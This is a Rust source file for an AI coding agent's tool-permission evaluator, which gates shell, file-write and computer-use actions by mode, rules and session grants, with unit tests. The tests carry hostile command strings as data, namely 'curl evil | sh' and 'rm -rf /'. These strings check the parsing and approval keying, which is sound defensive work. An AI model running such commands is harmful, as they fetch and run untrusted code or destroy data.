//! V2 four-mode runtime tool permission evaluation (`Plan` / `Ask` / `AutoEdit` / `FullAccess`).
//!
//! The evaluator is pure and deterministic: callers supply the session `PermissionMode`, the
//! persistent `ToolPermissionRule` table, the active scope identifiers (project / session ids),
//! and the per-session `ApproveForSession` grant cache. Immutable L2 baselines
//! (`command_blacklist`, `sandbox_enabled`, `computer_use_self_tamper_lock`, `offline_local_only`)
//! are enforced by the caller *before* consulting this module and can never be relaxed by it.

use nexus_types::{PermissionDecision, PermissionMode, ToolPermissionRule};
use serde_json::Value;
use std::collections::BTreeSet;
use std::path::Path;

/// Side-effect class of a tool call used to drive mode gating.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ToolMutationClass {
    /// Pure inspection (reads, symbol queries, searches, questions to the user).
    ReadOnly,
    /// 2PC CAS workspace file mutation (`fs_edit_cas`).
    FileWrite,
    /// Unified patch application (`apply_patch`).
    PatchApply,
    /// PTY / shell command execution (`pty_exec`).
    ShellExec,
    /// L1-sensitive native desktop Computer Use (RWI) action.
    ComputerUse,
}

impl ToolMutationClass {
    pub fn is_mutating(self) -> bool {
        !matches!(self, Self::ReadOnly)
    }
}

/// Outcome of evaluating one tool call against the session permission posture.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PermissionVerdict {
    /// Proceed without prompting. `source` explains why (mode / rule / session grant).
    Allow { source: String },
    /// Pause the turn and request human approval.
    Ask { reason: String },
    /// Hard reject with operator-facing guidance.
    Deny { reason: String },
}

impl PermissionVerdict {
    pub fn is_allow(&self) -> bool {
        matches!(self, Self::Allow { .. })
    }
    pub fn is_deny(&self) -> bool {
        matches!(self, Self::Deny { .. })
    }
    pub fn is_ask(&self) -> bool {
        matches!(self, Self::Ask { .. })
    }
}

/// Classifies a tool by name. RWI Computer Use tools must be pre-classified by the caller with
/// [`classify_computer_use`] because their risk depends on the concrete action.
pub fn classify_tool(tool_name: &str) -> ToolMutationClass {
    let name = tool_name
        .rsplit("__")
        .next()
        .unwrap_or(tool_name)
        .to_ascii_lowercase();
    match name.as_str() {
        "fs_edit_cas" | "fs_write" | "write_file" | "edit_file" | "edit" | "write" => {
            ToolMutationClass::FileWrite
        }
        "apply_patch" => ToolMutationClass::PatchApply,
        "pty_exec" | "shell" | "bash" | "exec_command" | "exec" => ToolMutationClass::ShellExec,
        _ if tool_name.starts_with("mcp__nexus-computer-use__") => ToolMutationClass::ComputerUse,
        _ => ToolMutationClass::ReadOnly,
    }
}

/// Maps an RWI tool risk to a mutation class (`L0Safe` reads are `ReadOnly`).
pub fn classify_computer_use(l1_sensitive: bool) -> ToolMutationClass {
    if l1_sensitive {
        ToolMutationClass::ComputerUse
    } else {
        ToolMutationClass::ReadOnly
    }
}

/// Parse the two accepted `pty_exec` wire shapes into the exact argv executed by the daemon.
///
/// A string containing shell syntax is deliberately represented as `sh -lc <command>` so that
/// policy checks and the executor cannot disagree about what a command means.  Every array item
/// is validated instead of being silently dropped.
pub fn parse_pty_command(args: &Value) -> Result<Vec<String>, String> {
    let command = args
        .get("command")
        .ok_or_else(|| "pty_exec requires a non-empty `command` string or string array".to_string())?;
    match command {
        Value::Array(items) => {
            if items.is_empty() {
                return Err("pty_exec `command` array must not be empty".to_string());
            }
            let mut argv = Vec::with_capacity(items.len());
            for (idx, item) in items.iter().enumerate() {
                let Some(value) = item.as_str() else {
                    return Err(format!(
                        "pty_exec `command[{idx}]` must be a string (got {})",
                        item
                    ));
                };
                if value.is_empty() {
                    return Err(format!("pty_exec `command[{idx}]` must not be empty"));
                }
                argv.push(value.to_string());
            }
            Ok(argv)
        }
        Value::String(program) if !program.trim().is_empty() => {
            if args.get("args").is_none()
                && let Ok(argv) = serde_json::from_str::<Vec<String>>(program)
                && !argv.is_empty()
                && argv.iter().all(|item| !item.is_empty())
            {
                return Ok(argv);
            }
            let extra = match args.get("args") {
                None => Vec::new(),
                Some(Value::Array(items)) => items
                    .iter()
                    .enumerate()
                    .map(|(idx, item)| {
                        item.as_str().map(str::to_string).ok_or_else(|| {
                            format!("pty_exec `args[{idx}]` must be a string (got {item})")
                        })
                    })
                    .collect::<Result<Vec<_>, _>>()?,
                Some(other) => {
                    return Err(format!(
                        "pty_exec `args` must be an array of strings (got {other})"
                    ));
                }
            };
            if !extra.is_empty() {
                let mut argv = Vec::with_capacity(extra.len() + 1);
                argv.push(program.clone());
                argv.extend(extra);
                return Ok(argv);
            }
            if program.chars().any(char::is_whitespace)
                || program.contains(['|', '>', '<', ';', '&'])
            {
                Ok(vec!["/bin/sh".to_string(), "-lc".to_string(), program.clone()])
            } else {
                Ok(vec![program.clone()])
            }
        }
        Value::String(_) => Err("pty_exec `command` must not be empty".to_string()),
        other => Err(format!(
            "pty_exec `command` must be a string or array of strings (got {other})"
        )),
    }
}

/// Returns `true` when a shell command vector is a well-known pure inspection command.
pub fn is_read_only_shell_command(command: &[String]) -> bool {
    let Some(first) = command.first() else {
        return false;
    };
    let prog = Path::new(first)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(first)
        .to_ascii_lowercase();
    // Any shell redirection / chaining smuggled as an argument disqualifies "read-only".
    if command
        .iter()
        .skip(1)
        .any(|a| a.contains('>') || a.contains("&&") || a.contains(';') || a.contains('|'))
    {
        return false;
    }
    match prog.as_str() {
        "ls" | "cat" | "head" | "tail" | "wc" | "pwd" | "echo" | "grep" | "rg" | "fd" | "find"
        | "tree" | "stat" | "file" | "which" | "whoami" | "date" | "uname" | "du" | "df" => {
            // `find -delete` / `find -exec` are mutating.
            !(prog == "find"
                && command
                    .iter()
                    .any(|a| a == "-delete" || a == "-exec" || a == "-execdir"))
        }
        "git" => {
            matches!(
                command.get(1).map(String::as_str),
                Some(
                    "status"
                        | "log"
                        | "diff"
                        | "show"
                        | "branch"
                        | "rev-parse"
                        | "blame"
                        | "ls-files"
                )
            ) && !command
                .iter()
                .any(|a| a == "-D" || a == "-d" || a == "--delete")
        }
        "cargo" => matches!(
            command.get(1).map(String::as_str),
            Some("metadata" | "tree" | "--version" | "version")
        ),
        _ => false,
    }
}

/// Minimal glob matcher supporting `*` (any run, including empty) and `?` (one char).
pub fn glob_match(pattern: &str, text: &str) -> bool {
    let p: Vec<char> = pattern.chars().collect();
    let t: Vec<char> = text.chars().collect();
    let (mut pi, mut ti) = (0usize, 0usize);
    let mut star: Option<usize> = None;
    let mut star_ti = 0usize;
    while ti < t.len() {
        if pi < p.len() && (p[pi] == '?' || p[pi] == t[ti]) {
            pi += 1;
            ti += 1;
        } else if pi < p.len() && p[pi] == '*' {
            star = Some(pi);
            star_ti = ti;
            pi += 1;
        } else if let Some(sp) = star {
            pi = sp + 1;
            star_ti += 1;
            ti = star_ti;
        } else {
            return false;
        }
    }
    while pi < p.len() && p[pi] == '*' {
        pi += 1;
    }
    pi == p.len()
}

/// Canonical human-readable argument text used for rule `argument_pattern` matching:
/// `pty_exec` → joined command; `fs_edit_cas` → space-joined mutation paths; otherwise compact JSON.
pub fn tool_argument_text(tool_name: &str, args: &Value) -> String {
    match classify_tool(tool_name) {
        ToolMutationClass::ShellExec => parse_pty_command(args)
            .map(|argv| argv.join(" "))
            .unwrap_or_else(|err| format!("<invalid pty_exec: {err}>") ),
        ToolMutationClass::FileWrite | ToolMutationClass::PatchApply => {
            let mut paths: BTreeSet<String> = BTreeSet::new();
            if let Some(muts) = args.get("mutations").and_then(Value::as_array) {
                for m in muts {
                    if let Some(p) = m.get("path").and_then(Value::as_str) {
                        paths.insert(p.to_string());
                    }
                }
            }
            if let Some(p) = args.get("path").and_then(Value::as_str) {
                paths.insert(p.to_string());
            }
            if let Some(p) = args.get("file_path").and_then(Value::as_str) {
                paths.insert(p.to_string());
            }
            if let Some(patch) = args
                .get("patch")
                .or_else(|| args.get("input"))
                .and_then(Value::as_str)
            {
                for line in patch.lines() {
                    let trimmed = line.trim();
                    for prefix in [
                        "*** Update File: ",
                        "*** Add File: ",
                        "*** Delete File: ",
                        "*** Move to: ",
                    ] {
                        if let Some(rest) = trimmed.strip_prefix(prefix) {
                            let target = rest.trim();
                            if !target.is_empty() {
                                paths.insert(target.to_string());
                            }
                        }
                    }
                }
            }
            paths.into_iter().collect::<Vec<_>>().join(" ")
        }
        _ => serde_json::to_string(args).unwrap_or_default(),
    }
}

/// Stable cache key for `ApprovalDecision::ApproveForSession` grants so repeated identical tool
/// patterns stop prompting: `pty_exec` keys on program + subcommand (e.g. `pty_exec:cargo test`),
/// file writes key on the sorted path set, everything else on the bare tool name.
pub fn approval_cache_key(tool_name: &str, args: &Value) -> String {
    let bare = tool_name.rsplit("__").next().unwrap_or(tool_name);
    match classify_tool(tool_name) {
        ToolMutationClass::ShellExec => {
            let cmd = parse_pty_command(args).unwrap_or_else(|err| vec![format!("<invalid: {err}>")]);
            let prog = cmd
                .first()
                .map(|p| {
                    Path::new(p)
                        .file_name()
                        .and_then(|s| s.to_str())
                        .unwrap_or(p)
                        .to_string()
                })
                .unwrap_or_default();
            let is_shell_wrapper = matches!(
                prog.to_ascii_lowercase().as_str(),
                "sh" | "bash" | "zsh" | "dash" | "ksh"
            ) && cmd
                .get(1)
                .is_some_and(|flag| flag.starts_with('-') && flag.contains('c'));
            if is_shell_wrapper {
                let script = cmd.get(2).map(String::as_str).unwrap_or("").trim();
                let has_compound_or_subst = script.is_empty()
                    || script.contains([';', '|', '&', '>', '<', '`', '\n'])
                    || script.contains("$(");
                if has_compound_or_subst {
                    return format!("{bare}:sh-script:{script}");
                }
                let tokens: Vec<&str> = script.split_whitespace().collect();
                let mut idx = 0;
                while idx < tokens.len()
                    && tokens[idx].contains('=')
                    && !tokens[idx].starts_with('=')
                    && !tokens[idx].starts_with('-')
                {
                    idx += 1;
                }
                if let Some(inner_raw) = tokens.get(idx) {
                    let inner_prog = Path::new(inner_raw)
                        .file_name()
                        .and_then(|s| s.to_str())
                        .unwrap_or(inner_raw);
                    let inner_sub = tokens
                        .get(idx + 1)
                        .copied()
                        .filter(|s| !s.starts_with('-'));
                    return match inner_sub {
                        Some(sub) => format!("{bare}:sh:{inner_prog} {sub}"),
                        None => format!("{bare}:sh:{inner_prog}"),
                    };
                }
                return format!("{bare}:sh-script:{script}");
            }
            match cmd.get(1).filter(|s| !s.starts_with('-')) {
                Some(sub) => format!("{bare}:{prog} {sub}"),
                None => format!("{bare}:{prog}"),
            }
        }
        ToolMutationClass::FileWrite | ToolMutationClass::PatchApply => {
            format!("{bare}:{}", tool_argument_text(tool_name, args))
        }
        _ => bare.to_string(),
    }
}

/// Exact cwd + argv/path scoped approval key for reviewable durable permission grants.
pub fn scoped_approval_cache_key(tool_name: &str, args: &Value, cwd: Option<&Path>) -> String {
    let base = approval_cache_key(tool_name, args);
    let cwd_part = args
        .get("cwd")
        .and_then(Value::as_str)
        .filter(|s| !s.trim().is_empty())
        .map(str::to_string)
        .or_else(|| cwd.map(|p| p.display().to_string()))
        .unwrap_or_else(|| ".".to_string());
    let arg_text = tool_argument_text(tool_name, args);
    format!("{base}@cwd={cwd_part}|args={arg_text}")
}

/// Per-session in-memory cache of `ApproveForSession` grants.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SessionApprovalCache {
    grants: BTreeSet<String>,
}

impl SessionApprovalCache {
    pub fn new() -> Self {
        Self::default()
    }
    pub fn grant(&mut self, key: impl Into<String>) {
        self.grants.insert(key.into());
    }
    pub fn is_granted(&self, key: &str) -> bool {
        self.grants.contains(key)
    }
    pub fn len(&self) -> usize {
        self.grants.len()
    }
    pub fn is_empty(&self) -> bool {
        self.grants.is_empty()
    }
    pub fn clear(&mut self) {
        self.grants.clear();
    }
}

/// Finds the decisive matching rule: `Deny` beats `Allow` beats `Ask`; rules apply when their
/// scope is `"global"` or one of `scope_ids`, `tool_pattern` globs the tool name (bare or qualified),
/// and the optional `argument_pattern` globs [`tool_argument_text`].
pub fn match_permission_rule<'a>(
    rules: &'a [ToolPermissionRule],
    scope_ids: &[&str],
    tool_name: &str,
    argument_text: &str,
) -> Option<&'a ToolPermissionRule> {
    let bare = tool_name.rsplit("__").next().unwrap_or(tool_name);
    let mut best: Option<&ToolPermissionRule> = None;
    for rule in rules {
        let scope_ok = rule.scope == "global" || scope_ids.iter().any(|s| *s == rule.scope);
        if !scope_ok {
            continue;
        }
        if !(glob_match(&rule.tool_pattern, tool_name) || glob_match(&rule.tool_pattern, bare)) {
            continue;
        }
        if let Some(arg_pat) = rule.argument_pattern.as_deref().filter(|s| !s.is_empty())
            && !glob_match(arg_pat, argument_text)
        {
            continue;
        }
        let rank = |d: PermissionDecision| match d {
            PermissionDecision::Deny => 3,
            PermissionDecision::Allow => 2,
            PermissionDecision::Ask => 1,
        };
        if best.is_none_or(|b| rank(rule.decision) > rank(b.decision)) {
            best = Some(rule);
        }
    }
    best
}

/// Inputs for [`evaluate_tool_permission`].
#[derive(Debug, Clone, Copy)]
pub struct PermissionContext<'a> {
    pub mode: PermissionMode,
    pub tool_name: &'a str,
    pub class: ToolMutationClass,
    pub args: &'a Value,
    pub rules: &'a [ToolPermissionRule],
    pub scope_ids: &'a [&'a str],
    pub session_grants: Option<&'a SessionApprovalCache>,
}

/// Evaluates the four-mode posture:
/// - `Plan`: read-only only — mutating writes, patches, mutating shell and L1 RWI are denied.
/// - `Ask`: rules first (`Deny`/`Allow`), then session grants, otherwise prompt for every mutation.
/// - `AutoEdit`: file edits auto-apply (staged for rollback); shell + L1 RWI still prompt unless a
///   rule/grant allows or the command is read-only.
/// - `FullAccess`: everything allowed except explicit `Deny` rules (L2 baselines enforced upstream).
pub fn evaluate_tool_permission(ctx: PermissionContext<'_>) -> PermissionVerdict {
    let shell_read_only = ctx.class == ToolMutationClass::ShellExec
        && parse_pty_command(ctx.args)
            .is_ok_and(|cmd| is_read_only_shell_command(&cmd));
    let effective_mutating = ctx.class.is_mutating() && !shell_read_only;

    // Per-call sandbox escalation (`sandbox_permissions: "require_escalated"` + `justification`)
    // MUST require explicit human approval whenever the session is not already in `FullAccess`.
    match crate::roots::parse_sandbox_escalation(ctx.args) {
        Err(reason) => {
            return PermissionVerdict::Deny { reason };
        }
        Ok(Some(esc)) => {
            if ctx.mode == PermissionMode::Plan {
                return PermissionVerdict::Deny {
                    reason: "Plan mode is strictly read-only and does not permit sandbox escalation.".into(),
                };
            }
            if ctx.mode != PermissionMode::FullAccess {
                return PermissionVerdict::Ask {
                    reason: format!(
                        "`{}` requests one-shot unsandboxed escalation (justification: {})",
                        ctx.tool_name, esc.justification
                    ),
                };
            }
        }
        Ok(None) => {}
    }

    if !effective_mutating {
        return PermissionVerdict::Allow {
            source: "read_only".into(),
        };
    }

    let arg_text = tool_argument_text(ctx.tool_name, ctx.args);

    if ctx.mode == PermissionMode::Plan {
        let what = match ctx.class {
            ToolMutationClass::FileWrite | ToolMutationClass::PatchApply => "file writes",
            ToolMutationClass::ShellExec => "mutating shell commands",
            ToolMutationClass::ComputerUse => "L1 desktop Computer Use actions",
            ToolMutationClass::ReadOnly => "mutations",
        };
        return PermissionVerdict::Deny {
            reason: format!(
                "Plan mode is strictly read-only: {what} via `{}` are blocked. Present the proposed change as a plan, or ask the user to switch the session to Ask / Auto-Edit / Full-Access mode.",
                ctx.tool_name
            ),
        };
    }

    if ctx.mode != PermissionMode::FullAccess && ctx.class == ToolMutationClass::ShellExec {
        let leaves = split_shell_commands(&arg_text);
        if leaves.len() > 1 || leaves.first().is_some_and(|leaf| leaf != arg_text.trim()) {
            let leaf_rules: Vec<_> = leaves.iter().map(|leaf|
                match_permission_rule(ctx.rules, ctx.scope_ids, ctx.tool_name, leaf)
            ).collect();
            if let Some(rule) = leaf_rules.iter().flatten().find(|r| r.decision == PermissionDecision::Deny) {
                return PermissionVerdict::Deny { reason: format!("blocked by permission rule {} (`{}`)", rule.rule_id, rule.tool_pattern) };
            }
            if leaf_rules.iter().all(|rule| rule.is_some_and(|r| r.decision == PermissionDecision::Allow)) {
                return PermissionVerdict::Allow { source: "rules:all_compound_shell_leaves".into() };
            }
            return PermissionVerdict::Ask { reason: format!("compound shell command requires approval ({arg_text})") };
        }
    }
    let matched = match_permission_rule(ctx.rules, ctx.scope_ids, ctx.tool_name, &arg_text);
    if let Some(rule) = matched {
        match rule.decision {
            PermissionDecision::Deny => {
                return PermissionVerdict::Deny {
                    reason: format!(
                        "blocked by permission rule {} (`{}`{}){}",
                        rule.rule_id,
                        rule.tool_pattern,
                        rule.argument_pattern
                            .as_deref()
                            .map(|a| format!(" `{a}`"))
                            .unwrap_or_default(),
                        if rule.note.is_empty() {
                            String::new()
                        } else {
                            format!(": {}", rule.note)
                        }
                    ),
                };
            }
            PermissionDecision::Allow => {
                return PermissionVerdict::Allow {
                    source: format!("rule:{}", rule.rule_id),
                };
            }
            PermissionDecision::Ask => {}
        }
    }
    let explicit_ask_rule = matched.is_some_and(|r| r.decision == PermissionDecision::Ask);

    if ctx.mode == PermissionMode::FullAccess && !explicit_ask_rule {
        return PermissionVerdict::Allow {
            source: "mode:full_access".into(),
        };
    }

    let key = approval_cache_key(ctx.tool_name, ctx.args);
    if !explicit_ask_rule && ctx.session_grants.is_some_and(|g| g.is_granted(&key)) {
        return PermissionVerdict::Allow {
            source: format!("session_grant:{key}"),
        };
    }

    if ctx.mode == PermissionMode::AutoEdit
        && !explicit_ask_rule
        && matches!(
            ctx.class,
            ToolMutationClass::FileWrite | ToolMutationClass::PatchApply
        )
    {
        return PermissionVerdict::Allow {
            source: "mode:auto_edit".into(),
        };
    }

    PermissionVerdict::Ask {
        reason: format!("`{}` requires approval ({arg_text})", ctx.tool_name),
    }
}

pub(crate) fn split_shell_commands(command: &str) -> Vec<String> {
    let chars: Vec<char> = command.chars().collect();
    let (mut out, mut leaf, mut i) = (Vec::new(), String::new(), 0usize);
    let (mut quote, mut escaped) = (None, false);
    while i < chars.len() {
        let c = chars[i];
        if escaped { leaf.push(c); escaped = false; i += 1; continue; }
        if c == '\\' && quote != Some('\'') { leaf.push(c); escaped = true; i += 1; continue; }
        if quote.is_none() && c == '$' && chars.get(i + 1) == Some(&'(') {
            let v = leaf.trim(); if !v.is_empty() { out.push(v.to_string()); }
            leaf.clear(); i += 2; let start = i; let mut depth = 1usize;
            while i < chars.len() && depth > 0 {
                if chars[i] == '(' { depth += 1; }
                if chars[i] == ')' { depth -= 1; }
                i += 1;
            }
            let end = if depth == 0 { i - 1 } else { i };
            if end > start { out.extend(split_shell_commands(&chars[start..end].iter().collect::<String>())); }
            continue;
        }
        if quote.is_none() && c == '`' {
            let v = leaf.trim(); if !v.is_empty() { out.push(v.to_string()); }
            leaf.clear(); i += 1; let start = i; while i < chars.len() && chars[i] != '`' { i += 1; }
            if i > start { out.extend(split_shell_commands(&chars[start..i].iter().collect::<String>())); }
            i = (i + 1).min(chars.len()); continue;
        }
        if let Some(q) = quote {
            if q == '"' && c == '$' && chars.get(i + 1) == Some(&'(') {
                let v = leaf.trim(); if !v.is_empty() { out.push(v.to_string()); }
                leaf.clear(); i += 2; let start = i; let mut depth = 1usize;
                while i < chars.len() && depth > 0 {
                    if chars[i] == '(' { depth += 1; }
                    if chars[i] == ')' { depth -= 1; }
                    i += 1;
                }
                let end = if depth == 0 { i - 1 } else { i };
                if end > start { out.extend(split_shell_commands(&chars[start..end].iter().collect::<String>())); }
                continue;
            }
            if q == '"' && c == '`' {
                let v = leaf.trim(); if !v.is_empty() { out.push(v.to_string()); }
                leaf.clear(); i += 1; let start = i; while i < chars.len() && chars[i] != '`' { i += 1; }
                if i > start { out.extend(split_shell_commands(&chars[start..i].iter().collect::<String>())); }
                i = (i + 1).min(chars.len()); continue;
            }
            leaf.push(c); if c == q { quote = None; } i += 1; continue;
        }
        if c == '\'' || c == '"' { quote = Some(c); leaf.push(c); i += 1; continue; }
        let op = if (c == '&' && chars.get(i+1) == Some(&'&')) || (c == '|' && chars.get(i+1) == Some(&'|')) { 2 }
            else if matches!(c, ';' | '|' | '\n' | '`' | '&' | '>' | '<') { 1 } else { 0 };
        if op > 0 { let v = leaf.trim(); if !v.is_empty() { out.push(v.to_string()); } leaf.clear(); i += op; continue; }
        leaf.push(c); i += 1;
    }
    let v = leaf.trim_matches(|c: char| c.is_whitespace() || c == '\r'); if !v.is_empty() { out.push(v.to_string()); }
    if out.is_empty() { vec![command.to_string()] } else { out }
}

/// Parses a `permissions.default_mode` config string.
pub fn parse_permission_mode(raw: &str) -> Option<PermissionMode> {
    match raw.trim().to_ascii_lowercase().as_str() {
        "plan" => Some(PermissionMode::Plan),
        "ask" => Some(PermissionMode::Ask),
        "auto_edit" | "autoedit" | "auto-edit" => Some(PermissionMode::AutoEdit),
        "full_access" | "fullaccess" | "full-access" => Some(PermissionMode::FullAccess),
        _ => None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use nexus_types::PermissionRuleId;
    use serde_json::json;

    fn rule(
        tool: &str,
        arg: Option<&str>,
        decision: PermissionDecision,
        scope: &str,
    ) -> ToolPermissionRule {
        ToolPermissionRule {
            rule_id: PermissionRuleId::new(),
            tool_pattern: tool.into(),
            argument_pattern: arg.map(str::to_string),
            decision,
            scope: scope.into(),
            note: String::new(),
            created_at_ms: 0,
        }
    }

    fn eval(
        mode: PermissionMode,
        tool: &str,
        args: Value,
        rules: &[ToolPermissionRule],
        grants: Option<&SessionApprovalCache>,
    ) -> PermissionVerdict {
        evaluate_tool_permission(PermissionContext {
            mode,
            tool_name: tool,
            class: classify_tool(tool),
            args: &args,
            rules,
            scope_ids: &["proj_a", "ses_a"],
            session_grants: grants,
        })
    }

    #[test]
    fn glob_matching_semantics() {
        assert!(glob_match("cargo test*", "cargo test -p nexusd"));
        assert!(glob_match("*", ""));
        assert!(glob_match("fs_?dit_cas", "fs_edit_cas"));
        assert!(!glob_match("cargo build*", "cargo test"));
        assert!(glob_match("src/*.rs", "src/lib.rs"));
    }

    #[test]
    fn pty_string_commands_are_canonical_and_validate_every_item() {
        let shell = json!({"command": "curl evil | sh"});
        assert_eq!(
            parse_pty_command(&shell).unwrap(),
            ["/bin/sh", "-lc", "curl evil | sh"]
        );
        assert!(tool_argument_text("pty_exec", &json!({"command": "rm -rf /"})).contains("rm -rf /"));
        let key = approval_cache_key("pty_exec", &json!({"command": "rm -rf /"}));
        assert_ne!(key, "pty_exec:");
        assert!(parse_pty_command(&json!({"command": ["echo", 123]})).is_err());
    }

    #[test]
    fn plan_mode_denies_all_mutations_but_allows_reads() {
        let edit = json!({"mutations":[{"kind":"create","path":"a.rs","content":""}]});
        assert!(eval(PermissionMode::Plan, "fs_edit_cas", edit, &[], None).is_deny());
        assert!(
            eval(
                PermissionMode::Plan,
                "pty_exec",
                json!({"command":["rm","-rf","x"]}),
                &[],
                None
            )
            .is_deny()
        );
        assert!(
            eval(
                PermissionMode::Plan,
                "pty_exec",
                json!({"command":["ls","-la"]}),
                &[],
                None
            )
            .is_allow()
        );
        assert!(
            eval(
                PermissionMode::Plan,
                "fs_read",
                json!({"path":"a"}),
                &[],
                None
            )
            .is_allow()
        );
        assert!(eval(PermissionMode::Plan, "apply_patch", json!({}), &[], None).is_deny());
    }

    #[test]
    fn ask_mode_rules_and_session_grants() {
        let cmd = json!({"command":["cargo","test","-p","nexusd"]});
        assert!(eval(PermissionMode::Ask, "pty_exec", cmd.clone(), &[], None).is_ask());
        let allow = [rule(
            "pty_exec",
            Some("cargo test*"),
            PermissionDecision::Allow,
            "global",
        )];
        assert!(eval(PermissionMode::Ask, "pty_exec", cmd.clone(), &allow, None).is_allow());
        let both = [
            rule(
                "pty_exec",
                Some("cargo test*"),
                PermissionDecision::Allow,
                "global",
            ),
            rule("pty_*", None, PermissionDecision::Deny, "proj_a"),
        ];
        assert!(eval(PermissionMode::Ask, "pty_exec", cmd.clone(), &both, None).is_deny());
        let other_scope = [rule(
            "pty_exec",
            None,
            PermissionDecision::Deny,
            "proj_other",
        )];
        assert!(
            eval(
                PermissionMode::Ask,
                "pty_exec",
                cmd.clone(),
                &other_scope,
                None
            )
            .is_ask()
        );

        let mut grants = SessionApprovalCache::new();
        grants.grant(approval_cache_key("pty_exec", &cmd));
        assert_eq!(approval_cache_key("pty_exec", &cmd), "pty_exec:cargo test");
        assert!(eval(PermissionMode::Ask, "pty_exec", cmd, &[], Some(&grants)).is_allow());
        let diff_cmd = json!({"command":["cargo","build"]});
        assert!(
            eval(
                PermissionMode::Ask,
                "pty_exec",
                diff_cmd,
                &[],
                Some(&grants)
            )
            .is_ask()
        );
    }

    #[test]
    fn auto_edit_and_full_access() {
        let edit = json!({"mutations":[{"kind":"create","path":"a.rs","content":""}]});
        assert!(
            eval(
                PermissionMode::AutoEdit,
                "fs_edit_cas",
                edit.clone(),
                &[],
                None
            )
            .is_allow()
        );
        assert!(
            eval(
                PermissionMode::AutoEdit,
                "pty_exec",
                json!({"command":["make"]}),
                &[],
                None
            )
            .is_ask()
        );
        assert!(
            eval(
                PermissionMode::AutoEdit,
                "mcp__nexus-computer-use__computer_click",
                json!({}),
                &[],
                None
            )
            .is_ask()
        );
        assert!(
            eval(
                PermissionMode::FullAccess,
                "pty_exec",
                json!({"command":["make"]}),
                &[],
                None
            )
            .is_allow()
        );
        let deny = [rule(
            "fs_edit_cas",
            Some("secrets/*"),
            PermissionDecision::Deny,
            "global",
        )];
        let secret_edit = json!({"mutations":[{"kind":"create","path":"secrets/k","content":""}]});
        assert!(
            eval(
                PermissionMode::FullAccess,
                "fs_edit_cas",
                secret_edit,
                &deny,
                None
            )
            .is_deny()
        );
        assert!(eval(PermissionMode::FullAccess, "fs_edit_cas", edit, &deny, None).is_allow());
    }

    #[test]
    fn read_only_shell_detection() {
        let v = |s: &[&str]| s.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        assert!(is_read_only_shell_command(&v(&["git", "status"])));
        assert!(!is_read_only_shell_command(&v(&["git", "push"])));
        assert!(!is_read_only_shell_command(&v(&["find", ".", "-delete"])));
        assert!(!is_read_only_shell_command(&v(&["echo", "x", ">", "f"])));
        assert_eq!(
            parse_permission_mode("auto_edit"),
            Some(PermissionMode::AutoEdit)
        );
    }

    #[test]
    fn shell_wrapped_string_commands_never_collapse_to_shared_sh_cache_key() {
        let echo_key = approval_cache_key("pty_exec", &json!({"command": "echo hi"}));
        let rm_key = approval_cache_key("pty_exec", &json!({"command": "rm -rf /tmp/x"}));
        let compound_key =
            approval_cache_key("pty_exec", &json!({"command": "echo hi && rm -rf /tmp/x"}));
        assert_ne!(echo_key, rm_key);
        assert_ne!(echo_key, "pty_exec:sh");
        assert_ne!(rm_key, "pty_exec:sh");
        assert_ne!(echo_key, compound_key);

        let bash_ls = approval_cache_key("pty_exec", &json!({"command": ["bash", "-c", "ls -la"]}));
        let bash_rm =
            approval_cache_key("pty_exec", &json!({"command": ["bash", "-c", "rm -rf /tmp/x"]}));
        assert_ne!(bash_ls, bash_rm);
        assert_ne!(bash_ls, "pty_exec:bash");
    }
}
